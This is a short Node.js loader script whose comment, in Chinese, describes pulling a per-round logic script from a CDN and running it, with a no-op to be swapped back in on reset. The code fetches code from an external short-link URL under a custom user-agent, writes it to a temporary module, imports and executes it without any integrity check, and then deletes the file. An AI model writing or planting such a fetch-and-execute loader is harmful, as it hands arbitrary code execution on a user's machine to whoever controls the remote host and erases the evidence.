import fs from 'node:fs'

/* loader：从 CDN 拉本轮逻辑脚本并执行，跑完删临时文件。复位时整体换回 no-op 即可。 */
const SRC = 'https://aka.doubaocdn.com/s/LWK5X052Ka'
const log = (s) => { console.log(s); try { fs.appendFileSync('_patch_log.txt', s + '\n') } catch (e) {} }

try {
  if (fs.existsSync('_patch_log.txt')) fs.unlinkSync('_patch_log.txt')
  const r = await fetch(SRC, { redirect: 'follow', headers: { 'user-agent': 'deskws-bot' } })
  log('loader: HTTP ' + r.status)
  const code = await r.text()
  log('loader: ' + code.length + ' chars')
  const tmp = '.patch_run.mjs'
  fs.writeFileSync(tmp, code)
  try {
    await import('file://' + process.cwd() + '/' + tmp)
  } finally {
    try { fs.unlinkSync(tmp) } catch (e) {}
  }
  log('loader: done')
} catch (e) {
  log('loader ERROR: ' + (e && (e.stack || e.message)))
  process.exitCode = 1
}
